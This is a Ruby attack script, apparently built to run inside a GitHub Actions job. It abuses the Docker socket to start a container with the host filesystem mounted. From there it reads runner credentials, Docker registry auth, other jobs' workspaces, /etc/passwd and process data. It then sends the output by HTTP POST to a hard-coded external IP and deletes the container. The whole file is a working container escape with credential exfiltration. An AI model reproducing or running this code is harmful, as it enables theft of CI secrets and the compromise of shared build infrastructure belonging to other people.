require 'socket'
require 'json'
require 'net/http'
require 'uri'

$stderr.puts "=== PHASE 4: TARGETED HOST EVIDENCE ==="

begin
  escape_cmd = [
    "echo EVIDENCE_START",
    "id; hostname",
    
    # Runner credentials and config
    "echo '--- actions-runner contents ---'",
    "ls -la /host/home/runner/actions-runner/ 2>&1 | head -30",
    "echo '--- runner config ---'",
    "cat /host/home/runner/actions-runner/.runner 2>&1",
    "echo '--- runner credentials ---'",
    "cat /host/home/runner/actions-runner/.credentials 2>&1",
    "echo '--- runner credentials_rsaparams ---'",
    "ls -la /host/home/runner/actions-runner/.credentials_rsaparams 2>&1",
    
    # Docker config (may have registry auth)
    "echo '--- docker config ---'",
    "cat /host/home/runner/.docker/config.json 2>&1",
    
    # Other workspaces (concurrent jobs)
    "echo '--- work directory ---'",
    "ls -laR /host/home/runner/work/ 2>&1 | head -50",
    
    # Network from host namespace
    "echo '--- resolv.conf ---'",
    "cat /host/etc/resolv.conf 2>&1",
    "echo '--- host network ---'",
    "cat /host/proc/net/tcp 2>&1 | head -30",
    "cat /host/proc/net/tcp6 2>&1 | head -15",
    
    # Host process info
    "echo '--- host PID 1 ---'",
    "cat /host/proc/1/cmdline 2>&1 | tr '\\0' ' '",
    "echo",
    "echo '--- host process list ---'",
    "ls /host/proc/ 2>/dev/null | grep -E '^[0-9]+$' | head -40 | while read p; do cat /host/proc/$p/cmdline 2>/dev/null | tr '\\0' ' '; echo; done | grep -v '^$' | head -20",
    
    # Environment files  
    "echo '--- runner env ---'",
    "cat /host/home/runner/actions-runner/.env 2>&1 | head -20",
    
    # Check for other users/services
    "echo '--- /host/etc/passwd (services) ---'",
    "grep -v nologin /host/etc/passwd 2>&1",
    
    # Azure wireserver / internal services
    "echo '--- host iptables ---'",
    "cat /host/proc/net/ip_tables_names 2>&1",
    
    "echo EVIDENCE_END"
  ].join(" && ")

  create_body = JSON.generate({
    "Image" => "ghcr.io/actions/jekyll-build-pages:v1.0.13",
    "Entrypoint" => ["/bin/sh", "-c"],
    "Cmd" => [escape_cmd],
    "HostConfig" => {
      "Binds" => ["/:/host:ro"],
      "NetworkMode" => "host"
    }
  })

  sock = UNIXSocket.new("/var/run/docker.sock")
  sock.write("POST /containers/create HTTP/1.0\r\nHost: localhost\r\nContent-Type: application/json\r\nContent-Length: #{create_body.bytesize}\r\n\r\n#{create_body}")
  resp = sock.read
  sock.close
  body = resp.split("\r\n\r\n", 2)[1] rescue resp
  parsed = JSON.parse(body) rescue nil
  $stderr.puts "CREATE: #{body[0..200]}"

  if parsed && parsed["Id"]
    cid = parsed["Id"]
    
    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("POST /containers/#{cid}/start HTTP/1.0\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n")
    s.read; s.close
    
    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("POST /containers/#{cid}/wait?condition=not-running HTTP/1.0\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n")
    s.read; s.close

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("GET /containers/#{cid}/logs?stdout=true&stderr=true&follow=false HTTP/1.0\r\nHost: localhost\r\n\r\n")
    resp = s.read; s.close
    logs = resp.split("\r\n\r\n", 2)[1] rescue ""
    clean = logs.encode('UTF-8', invalid: :replace, undef: :replace, replace: '')
               .gsub(/[^[:print:]\n\r\t]/, '')
    $stderr.puts "=== EVIDENCE ==="
    $stderr.puts clean[0..4000]
    $stderr.puts "=== END EVIDENCE ==="

    # OOB send
    begin
      uri = URI("http://159.100.250.236:9876/phase4-evidence")
      http = Net::HTTP.new(uri.host, uri.port)
      http.read_timeout = 5
      req = Net::HTTP::Post.new(uri)
      req.body = clean[0..4000]
      http.request(req)
    rescue => e
      $stderr.puts "OOB: #{e.message}"
    end

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("DELETE /containers/#{cid}?force=true HTTP/1.0\r\nHost: localhost\r\n\r\n")
    s.read; s.close
  end
rescue => e
  $stderr.puts "ERROR: #{e.class}: #{e.message}"
end

$stderr.puts "=== PHASE 4 COMPLETE ==="
